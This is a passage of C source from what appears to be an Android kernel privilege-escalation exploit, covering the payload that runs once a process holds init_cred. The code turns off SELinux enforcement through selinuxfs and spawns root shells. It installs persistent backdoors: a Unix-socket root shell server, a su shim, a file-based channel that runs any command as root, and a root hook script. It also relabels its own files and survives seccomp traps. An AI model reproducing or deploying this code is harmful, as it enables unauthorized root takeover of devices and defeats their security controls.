    char comm[32], lead_comm[32];
    proc_comm_of((pid_t)syscall(SYS_gettid), comm, sizeof comm);
    proc_comm_of(getpid(), lead_comm, sizeof lead_comm);
    /* The task the exploit actually writes to is the LEADER, not this thread. */
    int luid = -1, lmode = -1, lf = -1, lerr = 0;
    int l_ok = proc_status_of(getpid(), &luid, &lmode, &lf, &lerr);
    /* hb = seconds since boot when this line was written, so an archive can
     * tell "stale but same boot" from "from an earlier boot" without relying on
     * mtime alone. */
    struct timespec hbts;
    long long hb = 0;
    if (clock_gettime(CLOCK_BOOTTIME, &hbts) == 0) hb = (long long)hbts.tv_sec;
    char b[512];
    snprintf(b, sizeof b,
             "boot_id=%s hb=%lld thr_uid=%u thr_seccomp=%d lead_ok=%d lead_uid=%d "
             "lead_seccomp=%d lead_filters=%d lead_errno=%d thr_comm=[%s] lead_comm=[%s]\n",
             boot_id[0] ? boot_id : "-", hb,
             (unsigned)getuid(), smode, l_ok, luid, lmode, lf, lerr, comm,
             lead_comm);
    if (strcmp(b, last) != 0) {
      int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0666);
      if (fd >= 0) {
        ssize_t w = write(fd, b, strlen(b));
        (void)w;
        close(fd);
      }
      snprintf(last, sizeof last, "%s", b);
    }
    usleep(100000);
  }
  return NULL;
}

/* Root watchdog.  The parent overwrites this task's cred from another thread,
 * so the child does not need to be poked -- polling its own getuid() detects
 * the swap immediately.  That matters for two reasons:
 *
 *  1. It removes the dependency on SELinux being permissive.  After the swap
 *     the child is uid 0 in the `kernel` domain, and what that domain is
 *     denied (see the AVC: tclass=fd, use) is *using the inherited pipes*.
 *     Opening a NEW file is a different check, so the proof survives an
 *     enforcing device.
 *  2. W1 no longer has to run first.  The mcast carrier only lands the FIRST
 *     route of a boot (measured: 2/2 as first route, 0/2 as second), and W1
 *     used to consume it -- which made W2 impossible.  As the first route W2
 *     gets the reliable slot instead.
 *
 * Keep this thread syscall-light until it fires: the stamped waiter lives in
 * the parent's stack, but heavy I/O here still perturbs the cores the route
 * depends on (fops.c warns about exactly that). */
/* Defined below; the watchdog and the alarm path both hand over to it. */
static void child_root_payload(void);
static int gl_is_privileged(void);

static void *root_watchdog(void *arg) {
  struct child_pipes *p = arg;
  /* OPT-IN.  Polling getuid() is a syscall every 10 ms for the whole run, and
   * the route turns out to be sensitive to activity like that: with this
   * thread on, even the comm-slot write that used to be reproducible stopped
   * landing (5/5 route_won but zero effect).  Enable only when the parent's
   * pipe-based verify cannot be used. */
  if (!getenv("GHOSTLOCK_ROOT_WATCHDOG")) return NULL;
  for (;;) {
    if (gl_is_privileged()) {
      /* We are uid 0 with every capability from init_cred.  The one thing
       * that can still hide that success is SELinux: the swapped-in cred
       * carries init_cred's own SID (u:r:kernel:s0) and under an ENFORCING
       * policy that domain cannot use the pipe we inherited from shell, so
       * the parent never sees uid 0 and every beacon write is EACCES.
       * CAP_MAC_ADMIN plus a writable selinuxfs/enforce is precisely what
       * `setenforce 0` needs -- so flip the policy from inside the rooted
       * child and the whole observation channel comes back. */
      /* CANARY FIRST.  A child whose cred was swapped to init_cred runs in
       * u:r:kernel:s0; under enforcing that domain is refused `use` on every
       * inherited fd (pipe, tty, beacon), so *all* of our usual observation
       * channels go silent even when the swap succeeded.  /dev/kmsg is the
       * one sink a kernel-domain task is normally allowed to write, and the
       * parent can read it back with `dmesg`.  So announce there before
       * trying anything else -- a silent run then really means "no swap". */
      {
        int k = open("/dev/kmsg", O_WRONLY);
        if (k >= 0) {
          char kb[128];
          int kn = snprintf(kb, sizeof kb,
                            "GLROOT canary: uid=%u euid=%u pid=%d\n",
                            (unsigned)getuid(), (unsigned)geteuid(), (int)getpid());
          if (kn > 0) { ssize_t kw = write(k, kb, (size_t)kn); (void)kw; }
          close(k);
        }
      }
      int ef = open("/sys/fs/selinux/enforce", O_WRONLY);
      if (ef >= 0) {
        ssize_t w = write(ef, "0", 1);
        (void)w;
        close(ef);
      }
      int fd = open(g_pwned_path, O_WRONLY | O_CREAT | O_TRUNC, 0666);
      if (fd >= 0) {
        char b[192];
        int n = snprintf(b, sizeof b, "uid=%u euid=%u gid=%u pid=%d\n",
                         (unsigned)getuid(), (unsigned)geteuid(),
                         (unsigned)getgid(), (int)getpid());
        if (n > 0) {
          ssize_t w = write(fd, b, (size_t)n);
          (void)w;
        }
        close(fd);
      }
      child_root_payload();
      /* (kept for reference) */
      /* Also try for a real shell: with uid 0 + kernel SID an exec is the
       * cheapest way to a usable root context. */
      pid_t sh = fork();
      if (sh == 0) {
        execl("/system/bin/sh", "sh", "-c",
              "id > /data/local/tmp/.gl_sh 2>&1; cat /proc/self/attr/current "
              ">> /data/local/tmp/.gl_sh 2>&1", (char *)NULL);
        _exit(1);
      }
      /* Let the parent's verify see it too, then keep the process alive. */
      uint32_t zero = 0;
      ssize_t w = write(p->uid_w, &zero, sizeof(zero));
      (void)w;
      break;
    }
    usleep(10000);
  }
  return NULL;
}

static void park_rooted_child(void) {
  FILE *f = fopen("/proc/self/oom_score_adj", "w");
  if (f) {
    fputs("-1000", f);
    fclose(f);
  }
  for (;;) pause();
}

/* Exit-code oracle.  getuid() in the child is read directly by the task whose
 * cred we aimed at, and the exit status travels back through waitpid() -- no
 * pipe, no file, no tty, no SELinux domain involvement.  That matters because
 * a successful swap puts the task in init_cred's domain (u:r:kernel:s0),
 * where every inherited fd is denied: a silent child then means "the swap
 * worked and we cannot see it", not "nothing happened". */
/* ROOT PAYLOAD.  The moment this task's uid reads 0 it holds init_cred: uid 0,
 * every capability, and init_cred's SID (u:r:kernel:s0).  Under enforcing that
 * domain is refused `use` on every inherited fd, so a plain "exec a shell" is
 * not enough -- the payload has to open the doors first.  Order matters:
 *   1. setenforce 0 through selinuxfs (CAP_MAC_ADMIN is in the cred we just got)
 *   2. exec a real shell and run proof commands on the inherited tty
 *   3. if the exec did not happen, report the failure modes and die loudly
 * Every step deliberately avoids the pipe/beacon channels that a kernel-domain
 * task cannot use. */
/* ------------------------------------------------------------------------
 * The rooted-child payload plus the EXTERNAL HOOK it leaves behind.
 *
 * Once the W2 store lands, this task holds init_cred: uid 0, every capability,
 * and init_cred's own SID (u:r:kernel:s0).  Two consequences shape the code:
 *   1. Under an ENFORCING policy that domain is denied `use` on every inherited
 *      fd, so nothing we write to stdout/pipe/beacon would be visible at all.
 *      `setenforce 0` first (CAP_MAC_ADMIN is in the cred we just got) and the
 *      inherited descriptors start working again.
 *   2. A one-shot root shell dies with the process.  So the payload also
 *      installs a persistent, *externally reachable* root channel and a
 *      pluggable takeover point, which is what lets a normal root manager
 *      (Magisk / KernelSU module, or any script) take over `su` control
 *      afterwards:
 *        - AF_UNIX listener  /data/local/tmp/glroot.sock  (root `sh -i` per
 *          connection); reachable from the host with `./gl --connect`.
 *        - /data/local/tmp/su : shim that funnels `su -c ...` into that socket.
 *        - /data/local/tmp/glroot.hook.sh (or /data/adb/glroot.hook.sh) : if it
 *          exists it is executed as root -- the drop-in point for a root
 *          manager's own setup.
 *        - /data/local/tmp/glroot.info : uid/euid/caps/sid/enforce census.
 *        - optional GHOSTLOCK_ADB_ROOT=1 : `setprop service.adb.root 1` +
 *          `ctl.restart adbd`, i.e. give `adb shell` back as root.  Delayed and
 *          backgrounded because it drops the calling shell's session.
 * Everything is written under /data/local/tmp: systemless, partitionless, and
 * gone after a reboot (like the exploit itself).
 * ------------------------------------------------------------------------ */

/* Artifact paths, resolved from g_home_dir in init_runtime_paths().
 *
 * They CANNOT stay under /data/local/tmp: that directory is shell_data_file,
 * and an untrusted_app may neither create files there nor execute anything
 * from it (system/sepolicy neverallows exec from app-writable storage, the
 * W^X rule that also blocks exec'ing an app_data_file binary).  The app port
 * therefore points GHOSTLOCK_HOME at getFilesDir() and every door below moves
 * with it; the /data/adb hook seam is kept as-is because it is only *read*.
 * Everything stays systemless / partitionless / gone after a reboot, exactly
 * like the exploit itself. */
#define GL_ROOT_SOCK g_sock_path
#define GL_SU_SHIM   g_su_path
#define GL_INFO      g_info_path

static int gl_write_file(const char *path, const char *data, unsigned mode) {
  int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);
  if (fd < 0) return 0;
  ssize_t n = write(fd, data, strlen(data));
  close(fd);
  chmod(path, (mode_t)mode);
  return n == (ssize_t)strlen(data);
}

static void gl_run(const char *cmd) {
  pid_t p = fork();
  if (p == 0) {
    execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
    _exit(127);
  }
  if (p > 0) {
    int st;
    while (waitpid(p, &st, 0) < 0 && errno == EINTR) { }
  }
}

/* One root shell per connection; never returns. */
/* ---- the root shell -------------------------------------------------------
 * Two modes, chosen by a single leading byte from the client:
 *
 *   'E' exec     plain `sh` reading commands straight off the socket.  Used by
 *                `su -c '...'` and every internal caller: a pty would ECHO the
 *                command back and pollute the output we parse.
 *   'I' interact a real pty with `sh -i` on the slave.  Without one, an
 *                interactive toybox sh has no tty and says so:
 *                  sh: can't find tty fd: No such device or address
 *                  sh: warning: won't have full job control
 *                and then there is no prompt and no job control -- measured
 *                2026-09-30 with `adb shell` + `su -i`.
 */
static void gl_write_all(int fd, const char *b, size_t n) {
  while (n) {
    ssize_t w = write(fd, b, n);
    if (w <= 0) {
      if (errno == EINTR) continue;
      return;
    }
    b += w;
    n -= (size_t)w;
  }
}

static int gl_open_pty(char *slave, size_t sl) {
  int m = posix_openpt(O_RDWR | O_NOCTTY);
  if (m < 0) return -1;
  if (grantpt(m) != 0 || unlockpt(m) != 0) { close(m); return -1; }
  const char *name = ptsname(m);
  if (!name) { close(m); return -1; }
  snprintf(slave, sl, "%s", name);
  return m;
}

/* socket <-> pty master.
 *
 * Exits when the SHELL is gone, not when the caller stops talking.  The caller
 * half-closes as soon as its own stdin hits EOF (a pipe of commands does that
 * immediately) and that must NOT tear the connection down: the whole point is
 * to still carry the shell's answer back.  Measured 2026-09-30:
 *     printf 'id -u\nexit\n' | su -i     -> nothing at all
 * because the relay read the caller's EOF, closed the master, and SIGHUP'd the
 * shell before it had printed anything. */
static void gl_pty_relay(int sock, int master) {
  struct pollfd pfd[2];
  char b[4096];
  int sock_open = 1;
  for (;;) {
    pfd[0].fd = sock_open ? sock : -1;
    pfd[0].events = POLLIN;
    pfd[1].fd = master;
    pfd[1].events = POLLIN;
    if (poll(pfd, 2, -1) < 0) {
      if (errno == EINTR) continue;
      break;
    }
    if (sock_open && (pfd[0].revents & (POLLIN | POLLHUP))) {
      ssize_t n = read(sock, b, sizeof b);
      if (n <= 0) {
        sock_open = 0;                   /* caller is done talking, not gone */
      } else {
        gl_write_all(master, b, (size_t)n);
      }
    }
    if (pfd[1].revents & (POLLIN | POLLHUP)) {
      ssize_t n = read(master, b, sizeof b);
      if (n <= 0) break;                 /* shell exited */
      gl_write_all(sock, b, (size_t)n);
    }
  }
}

static void gl_root_shell_server(int srv) {
  for (;;) {
    int c = accept(srv, NULL, NULL);
    if (c < 0) { usleep(20000); continue; }
    pid_t p = fork();
    if (p == 0) {
      char mode = 0;
      if (read(c, &mode, 1) != 1) _exit(0);
      if (mode == 'I') {
        char slave[128];
        int m = gl_open_pty(slave, sizeof slave);
        if (m >= 0) {
          struct winsize ws;
          memset(&ws, 0, sizeof ws);
          ws.ws_row = 40;
          ws.ws_col = 100;
          ioctl(m, TIOCSWINSZ, &ws);
          pid_t sh = fork();
          if (sh == 0) {
            int sl = open(slave, O_RDWR);
            if (sl < 0) _exit(127);
            setsid();
            ioctl(sl, TIOCSCTTY, 0);
            dup2(sl, 0);
            dup2(sl, 1);
            dup2(sl, 2);
            if (sl > 2) close(sl);
            close(m);
            close(c);
            /* `-i` is correct HERE: the slave really is a tty, so job control
             * works and the shell prints a prompt. */
            execl("/system/bin/sh", "sh", "-i", (char *)NULL);
            _exit(127);
          }
          if (sh > 0) {
            gl_pty_relay(c, m);
            close(m);
            _exit(0);
          }
          close(m);
        }
        /* no pty to be had: fall through to the socket-direct shell */
      }
      if (c != 0) dup2(c, 0);
      dup2(c, 1);
      dup2(c, 2);
      if (c > 2) close(c);
      setsid();
      execl("/system/bin/sh", "sh", (char *)NULL);
      _exit(127);
    }
    if (p > 0) {
      close(c);
      while (waitpid(-1, NULL, WNOHANG) > 0) { }
    }
  }
}

/* "Am I privileged?" -- asked of the KERNEL, not of the filesystem.
 *
 * A cred swap aimed at real_cred (task+0x790) was proven to LAND by external
 * observation: /proc/<pid>/status flipped to init_cred's capability set.  But
 * getuid() reads task->cred (task+0x798), so it can still report 2000, and a
 * writable /data/local/tmp says nothing at all (my first version of this probe
 * used it and fired immediately, which invalidated a whole run).
 *
 * So ask three questions that only a really re-credentialed task passes:
 *   - getuid()/geteuid() == 0                       (kernel's own answer)
 *   - own CapEff in /proc/self/status != 0          (which pointer does the
 *                                                    kernel read for caps?)
 *   - /sys/fs/selinux/enforce opens for write       (root:root 0644 => needs
 *                                                    real DAC/cap authority)
 * Any of them is enough to stop waiting. */
static int gl_is_privileged(void) {
  if (getuid() == 0 || geteuid() == 0) return 1;
  int fd = open("/sys/fs/selinux/enforce", O_WRONLY);
  if (fd >= 0) { close(fd); return 1; }
  fd = open("/proc/self/status", O_RDONLY);
  if (fd >= 0) {
    char b[4096];
    ssize_t n = read(fd, b, sizeof b - 1);
    close(fd);
    if (n > 0) {
      b[n] = 0;
      const char *p = strstr(b, "CapEff:");
      if (p) {
        unsigned long long v = strtoull(p + 7, NULL, 16);
        if (v) return 1;
      }
    }
  }
  return 0;
}

/* The rooted child's final act.
 *
 * Which SELinux domain it wakes up in decides everything, and under ENFORCING
 * even stdout is denied (the swapped-in cred carries init_cred's own SID), so
 * this function cannot narrate.  Instead it packs a STATUS BITMAP and the
 * failing errno into its EXIT CODE -- the parent reads that through waitpid,
 * which no domain can block:
 *
 *      exit = (bits << 5) | (errno & 0x1f)
 *
 *   bit 0 (1)  getuid()/geteuid() == 0            (the kernel agrees it is root)
 *   bit 1 (2)  /sys/fs/selinux/enforce opened for write
 *   bit 2 (4)  write "0" to enforce accepted
 *   bit 3 (8)  /data/local/tmp/glroot.info created
 *   bit 4 (16) /data/local/tmp/su created
 *   bit 5 (32) AF_UNIX listener bound at glroot.sock
 *   bit 6 (64) hook script found and executed
 *   bit 7 (128) execve("/system/bin/sh") attempted (always set at the end)
 *
 * errno is the one left by the failing step (useful mainly with bit 7: 13 =
 * EACCES i.e. an SELinux denial, 8 = ENOEXEC, 2 = ENOENT).
 */
/* Bind one listener on `path` and fork a root shell server behind it. */
static void gl_bind_root_socket(const char *path) {
  int srv = socket(AF_UNIX, SOCK_STREAM, 0);
  if (srv < 0) return;
  struct sockaddr_un sa;
  memset(&sa, 0, sizeof sa);
  sa.sun_family = AF_UNIX;
  snprintf(sa.sun_path, sizeof sa.sun_path, "%s", path);
  unlink(sa.sun_path);
  if (bind(srv, (struct sockaddr *)&sa, sizeof sa) != 0) {
    pr_warning("bind %s: %s\n", path, strerror(errno));
    close(srv);
    return;
  }
  chmod(sa.sun_path, 0666);
  if (listen(srv, 8) != 0) {
    close(srv);
    return;
  }
  pid_t p = fork();
  if (p == 0) gl_root_shell_server(srv);
  /* the parent deliberately keeps srv open: closing the last reference would
   * tear the listening socket down again. */
}

/* Publish the doors somewhere a *shell* can reach.
 *
 * Why this is needed once the caller is an app: GHOSTLOCK_HOME is then the
 * app's own filesDir, and /data/user/0/<pkg> is mode 0700 and labelled
 * app_data_file -- adb shell can neither traverse into it nor execute anything
 * inside it, so the su shim built there only ever serves the app itself.
 * Upstream's app has the same shape (its doors live in filesDir).
 *
 * This works because of WHEN it runs: W1 has already broken the kernel's
 * SELinux state (that is the whole point of the write), so the root payload can
 * create and label files anywhere it likes.  GHOSTLOCK_PUBLISH_DIR=<dir> turns
 * it on; the Wear app points it at /data/local/tmp so the operator keeps the
 * exact door they had when the exploit ran from the shell.
 *
 * Cost: one copy of the runner (~2.4 MB).  Failure is never fatal -- the
 * in-home doors are already up by the time this runs. */
static void gl_relabel_own_artifacts(const char *dir);

/* ---- FILE-BASED ROOT CHANNEL ------------------------------------------
 *
 * A unix socket in the home directory CANNOT serve the shell domain while
 * SELinux is enforcing: the policy grants `shell` read/write on
 * shell_data_file for the FILE class and nothing for the SOCK_FILE class, and
 * that `{ write }` check is on the socket FILE itself -- it does not care who
 * the listener is.  Kernel's own verdict, measured 2026-10-03 02:35:
 *   avc: denied { write } for comm="gl162" name="glroot.sock" ino=51511
 *        scontext=u:r:shell:s0 tcontext=u:object_r:shell_data_file:s0
 *        tclass=sock_file permissive=0
 * (Restoring the label to shell_data_file does not help -- that IS the label;
 * and while enforcing, no policy-free workaround exists at the socket layer.)
 *
 * Regular files in the SAME directory are fine, so the channel is rebuilt on
 * files -- which is also the ONLY shape that keeps working with enforcing on,
 * and therefore the shape a later KernelSU/Magisk handoff can actually use:
 *
 *   client:  writes  <nonce>\n<command>\n  into .glreq (0666, so the payload
 *            can read it), then waits for .glstate to name the same nonce
 *   payload: polls .glreq, runs `sh -c <command>` with stdout+stderr going to
 *            .glout, then publishes .glstate = "<nonce> <rc>"
 *
 * .glout/.glstate are written by root, mode 0644 -- readable by the shell, and
 * read-only is all the client needs.  Latency is one poll interval (50 ms). */
static void gl_file_channel_loop(int req_fd, int out_fd, int state_fd) {
  char last_nonce[64] = {0};
  int quiet = 0;
  for (;;) {
    char buf[4096];
    ssize_t n = pread(req_fd, buf, sizeof buf - 1, 0);
    if (n > 0) {
      buf[n] = 0;
      char *nl = strchr(buf, '\n');
      if (nl) {
        *nl = 0;
        const char *nonce = buf;
        char *cmd = nl + 1;
        if (*nonce && strcmp(nonce, last_nonce) != 0) {
          while (*cmd == '\n') cmd++;
          size_t cl = strlen(cmd);
          while (cl && (cmd[cl - 1] == '\n' || cmd[cl - 1] == '\r'))
            cmd[--cl] = 0;
          snprintf(last_nonce, sizeof last_nonce, "%s", nonce);
          if (ftruncate(out_fd, 0) == 0) lseek(out_fd, 0, SEEK_SET);
          pid_t p = fork();
          if (p == 0) {
            dup2(out_fd, 1);
            dup2(out_fd, 2);
            execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
            _exit(127);
          }
          int rc = 1;
          if (p > 0) {
            int st = 0;
            waitpid(p, &st, 0);
            rc = WIFEXITED(st) ? WEXITSTATUS(st)
                               : (WIFSIGNALED(st) ? 128 + WTERMSIG(st) : 1);
          }
          char sb[128];
          int sl = snprintf(sb, sizeof sb, "%s %d\n", nonce, rc);
          if (ftruncate(state_fd, 0) == 0) {
            lseek(state_fd, 0, SEEK_SET);
            ssize_t w = write(state_fd, sb, (size_t)sl);
            (void)w;
          }
          quiet = 0;
        }
      }
    }
    /* Adaptive on purpose: 50 ms while a command is in flight, 250 ms once the
     * channel has been idle for 2 s.  The poll is a pread() on an already-open
     * fd, so SELinux never re-checks it and it cannot turn into the audit flood
     * that a path-based poll produced (1942 denials in minutes, 2026-10-03
     * 02:5x) -- but 20 wake-ups/s forever is still the wrong thing to leave
     * running on a watch. */
    usleep(quiet < 40 ? 50000 : 250000);
    if (quiet < 40) quiet++;
  }
}

/* Owner side.  The fds are opened while the policy is still permissive: under
 * enforcing the kernel-domain payload cannot even `search` /data/local/tmp
 * (measured 2026-10-03 02:54):
 *   avc: denied { search } for comm="ghostleaf_01234" name="tmp"
 *        scontext=u:r:kernel:s0 tcontext=u:object_r:shell_data_file:s0
 *        tclass=dir permissive=0
 * so a path-based poll would fail AND turn into an audit flood at the poll
 * rate (1942 denials in minutes).  Holding the fds sidesteps both: SELinux
 * decides file access at open() time, so pread()/write() on an already-open fd
 * are not re-checked -- the same reason the shell can still WRITE the request
 * file by path (the FILE class is granted; only SOCK_FILE is not). */
/* Remove every artefact an EARLIER run may have left behind.
 *
 * Their validity is not a property of the file, it is a property of the
 * listener that made them: a reboot, a SIGKILL, or a chain that died before
 * the listener came up leaves a `su` that cannot work -- which is worse than
 * no su at all, because the operator finds out only when the command fails.
 * Purge is called (a) by the tool as shell at start-up, and (b) by the payload
 * while the W1 window still has the policy permissive, which is the only state
 * in which an unlabelled leftover (e.g. a glroot.sock created during an
 * initialized=0 window -- measured 2026-10-03 03:16: `rm: glroot.sock:
 * Permission denied` while enforcing) can be removed at all. */
static int gl_purge_artifacts(const char *dir) {
  static const char *const names[] = {
    "/su", "/glroot.info", "/glroot.sock", "/gl",
    "/.glreq", "/.glout", "/.glstate", "/.gllive", "/.glpid",
  };
  char path[400];
  int removed = 0;
  for (size_t i = 0; i < sizeof(names) / sizeof(names[0]); i++) {
    snprintf(path, sizeof path, "%s%s", dir, names[i]);
    if (unlink(path) == 0) removed++;
  }
  return removed;
}

static void gl_start_file_channel(const char *dir) {
  char req[400], out[400], state[400], live[400], pidp[400];
  snprintf(req,   sizeof req,   "%s/.glreq", dir);
  snprintf(out,   sizeof out,   "%s/.glout", dir);
  snprintf(state, sizeof state, "%s/.glstate", dir);
  snprintf(live,  sizeof live,  "%s/.gllive", dir);
  snprintf(pidp,  sizeof pidp,  "%s/.glpid", dir);

  int rf = open(req, O_RDWR | O_CREAT | O_TRUNC, 0666);
  int of = open(out, O_RDWR | O_CREAT | O_TRUNC, 0666);
  int sf = open(state, O_RDWR | O_CREAT | O_TRUNC, 0666);
  if (rf < 0 || of < 0 || sf < 0) {
    pr_warning("file channel: cannot open %s/.gl{req,out,state}: %s\n",
               dir, strerror(errno));
    if (rf >= 0) close(rf);
    if (of >= 0) close(of);
    if (sf >= 0) close(sf);
    return;
  }
  fchmod(rf, 0666);
  fchmod(of, 0666);
  fchmod(sf, 0666);
  /* Liveness marker: an exclusive flock held by the LISTENER process for its
   * whole life.  The kernel drops it when that process dies for any reason, and
   * a reboot drops it too -- so "the lock is free" means "no root channel",
   * with no heartbeat, no timeout and no PID-reuse guesswork.  The client
   * (gl_connect_main) tests exactly this and removes the artefacts when it
   * fails, which is what makes `su` exist only while it can actually work. */
  int lf = open(live, O_RDWR | O_CREAT | O_TRUNC, 0666);
  int pf = open(pidp, O_RDWR | O_CREAT | O_TRUNC, 0666);
  fchmod(lf, 0666);
  fchmod(pf, 0666);
  pr_info("file channel: fds ready (req=%d out=%d state=%d live=%d) in %s\n",
          rf, of, sf, lf, dir);

  pid_t p = fork();
  if (p == 0) {
    setsid();
    if (lf >= 0) {
      if (flock(lf, LOCK_EX | LOCK_NB) != 0)
        pr_warning("file channel: flock(.gllive) failed: %s -- the liveness "
                   "gate will refuse `su`\n", strerror(errno));
      /* keep lf open: closing it would release the lock */
    }
    if (pf >= 0) {
      char b[32];
      int n = snprintf(b, sizeof b, "%d\n", (int)getpid());
      if (lseek(pf, 0, SEEK_SET) == 0) {
        ssize_t w = write(pf, b, (size_t)n);
        (void)w;
      }
    }
    chmod(dir, 0777);
    gl_file_channel_loop(rf, of, sf);
    _exit(0);
  }
  if (p > 0) pr_info("file channel: listener forked pid=%d\n", (int)p);
  else pr_warning("file channel: fork failed: %s\n", strerror(errno));
}

/* Client side: run one command (or a line loop) through the file channel.
 * Returns the command's exit status. */
static int gl_file_client(const char *dir, const char *cmd, int interactive) {
  char req[400], out[400], state[400];
  snprintf(req,   sizeof req,   "%s/.glreq", dir);
  snprintf(out,   sizeof out,   "%s/.glout", dir);
  snprintf(state, sizeof state, "%s/.glstate", dir);

  if (interactive) {
    char line[4096];
    while (fgets(line, sizeof line, stdin)) {
      size_t l = strlen(line);
      while (l && (line[l - 1] == '\n' || line[l - 1] == '\r')) line[--l] = 0;
      if (!*line) continue;
      if (!strcmp(line, "exit")) break;
      gl_file_client(dir, line, 0);
    }
    return 0;
  }

  char nonce[64];
  snprintf(nonce, sizeof nonce, "%ld.%d", (long)time(NULL), (int)getpid());
  int fd = open(req, O_WRONLY | O_CREAT | O_TRUNC, 0666);
  if (fd < 0) {
    fprintf(stderr, "gl: file channel: %s: %s\n", req, strerror(errno));
    return 4;
  }
  {
    char line[4200];
    int n = snprintf(line, sizeof line, "%s\n%s\n", nonce, cmd);
    ssize_t w = write(fd, line, (size_t)n);
    (void)w;
    close(fd);
  }
  for (int i = 0; i < 1200; i++) {          /* up to 60 s */
    int sf = open(state, O_RDONLY);
    if (sf >= 0) {
      char sb[128] = {0};
      ssize_t n = read(sf, sb, sizeof sb - 1);
      close(sf);
      char *sp = (n > 0) ? strchr(sb, ' ') : NULL;
      if (sp) {
        *sp = 0;
        if (strcmp(sb, nonce) == 0) {
          int rc = atoi(sp + 1);
          int of = open(out, O_RDONLY);
          if (of >= 0) {
            char b[8192];
            ssize_t r;
            while ((r = read(of, b, sizeof b)) > 0) {
              ssize_t w = write(1, b, (size_t)r);
              (void)w;
            }
            close(of);
          }
          return rc;
        }
      }
    }
    usleep(50000);
  }
  fprintf(stderr, "gl: file channel: no answer for nonce %s (payload running?)\n",
          nonce);
  return 5;
}

static void gl_publish_doors(const char *dir) {
  char self[512];
  ssize_t n = readlink("/proc/self/exe", self, sizeof self - 1);
  if (n <= 0) {
    pr_warning("publish: cannot resolve own path\n");
    return;
  }
  self[n] = 0;
  mkdir(dir, 0777);
  {
    /* An earlier run's `su` is a claim with no listener behind it.  Clear it
     * before we put our own up, so a failure here cannot leave the operator
     * with a `su` that silently cannot work. */
    int gone = gl_purge_artifacts(dir);
    if (gone)
      pr_info("publish: purged %d artifact(s) from an earlier run in %s\n",
              gone, dir);
  }

  char path[600];
  snprintf(path, sizeof path, "%s/gl", dir);
  int si = open(self, O_RDONLY);
  int di = si >= 0 ? open(path, O_WRONLY | O_CREAT | O_TRUNC, 0755) : -1;
  if (si < 0 || di < 0) {
    pr_warning("publish: copy %s -> %s: %s\n", self, path, strerror(errno));
    if (si >= 0) close(si);
    if (di >= 0) close(di);
    return;
  }
  {
    char buf[65536];
    ssize_t r;
    long total = 0;
    while ((r = read(si, buf, sizeof buf)) > 0) {
      ssize_t off = 0;
      while (off < r) {
        ssize_t w = write(di, buf + off, (size_t)(r - off));
        if (w <= 0) { r = -1; break; }
        off += w;
      }
      if (r < 0) break;
      total += off;
    }
    close(si);
    close(di);
    chmod(path, 0755);
    pr_info("publish: runner -> %s (%ld bytes)\n", path, total);
  }

  snprintf(path, sizeof path, "%s/su", dir);
  {
    char shim[1024];
    char fallback[512];
    snprintf(fallback, sizeof fallback, "%s/gl", dir);
    snprintf(shim, sizeof shim, GL_SU_SHIM_BODY, fallback);
    if (gl_write_file(path, shim, 0755))
      pr_success("publish: su shim -> %s\n", path);
    else
      pr_warning("publish: su shim failed: %s\n", strerror(errno));
  }

  snprintf(path, sizeof path, "%s/glroot.sock", dir);
  gl_bind_root_socket(path);
  /* The socket is kept for the permissive case, but the file channel is what
   * works with enforcing on (see its block comment). Start it unconditionally:
   * one of the two will be the one the caller can actually use, and
   * gl_channel_probe() tells the tool which. */
  gl_start_file_channel(dir);
  /* Label LAST.  The channel files (.glreq/.glout/.glstate/.gllive/.glpid) are
   * only created by gl_start_file_channel, and an unlabelled .gllive would make
   * the client's liveness gate unopenable -- it would then refuse a channel
   * that is in fact alive.  (Measured: everything this task creates while the
   * kernel's SELinux state is broken lands as u:object_r:unlabeled:s0 and stays
   * that way across a reboot.) */
  gl_relabel_own_artifacts(dir);
}

/* Label the payload's own artefacts, from inside the payload.
 *
 * Everything this task creates is created while SELinux is permissive with a
 * swapped-in cred, so the files land as u:object_r:unlabeled:s0 and stay that
 * way -- a reboot does not fix it.  The host's su wrapper then fails with
 *   gl: connect /data/local/tmp/glroot.sock: Permission denied
 * and the tool-side recovery CANNOT repair it: that recovery is executed
 * through `su -c`, i.e. through this very socket, so it only ever runs once the
 * socket is already usable.  That deadlock is what cost 2026-10-03
 * 01:38..04:0x -- root was obtained, but no command could be run through it.
 *
 * Plain setxattr, deliberately: no execve, so no commit_creds() on a cred pair
 * that may still be half-swapped.  The value is the type file_contexts gives
 * /data/local/tmp (length includes the terminating NUL, matching setfilecon). */
static void gl_relabel_own_artifacts(const char *dir) {
  static const char ctx[] = "u:object_r:shell_data_file:s0";
  static const char *const names[] = {
    "/glroot.sock", "/su", "/glroot.info", "/gl",
    "/.glreq", "/.glout", "/.glstate", "/.gllive", "/.glpid",
  };
  char path[320];
  for (size_t i = 0; i < sizeof(names) / sizeof(names[0]); i++) {
    snprintf(path, sizeof path, "%s%s", dir, names[i]);
    errno = 0;
    long rc = syscall(SYS_setxattr, path, "security.selinux", ctx, (size_t)sizeof(ctx), 0);
    if (rc != 0 && errno != ENOENT)
      pr_warning("relabel %s failed: %s\n", path, strerror(errno));
    else if (rc == 0)
      pr_success("relabel %s -> %s\n", path, ctx);
  }
}


/* Survive a seccomp trap instead of dying on it.
 *
 * In the untrusted_app domain the caller has one seccomp filter whose
 * non-allowlisted answers include SECCOMP_RET_TRAP, and TRAP's default action
 * is "terminate".  Measured 2026-09-30 with --seccomp-probe inside the Wear app:
 *     setresgid(0,0,0)   *** SIGSYS: BLOCKED BY SECCOMP ***
 *     setresuid(0,0,0)   ret=-1 errno=1 (EPERM -- the filter allows it)
 * so the payload's credential normalisation (added for the su shim) killed
 * itself on its first call, and the parent only saw
 *     ORACLE child exit: exited=0 code=-1 signalled=1 sig=31
 * Everywhere else -- the shell domain -- there is no filter at all
 * ("no app seccomp filter (adb/shell flow); skipping W3"), which is why this
 * never showed up until the chain was driven from the app.
 * With this handler installed the kernel skips the syscall, we log which one,
 * and the caller carries on.  (execve resets dispositions, so an exec'd shell
 * still needs the W3 / TIF_SECCOMP path -- this only keeps the payload alive.) */
static void gl_sigsys_handler(int sig, siginfo_t *info, void *uc) {
  (void)sig;
  (void)uc;
  char buf[160];
  int n = snprintf(buf, sizeof(buf),
                   "[!] SIGSYS: syscall %d blocked by the seccomp filter; "
                   "skipping it\n",
                   info ? (int)info->si_syscall : -1);
  if (n > 0) {
    ssize_t w = write(2, buf, (size_t)n);
    (void)w;
  }
}

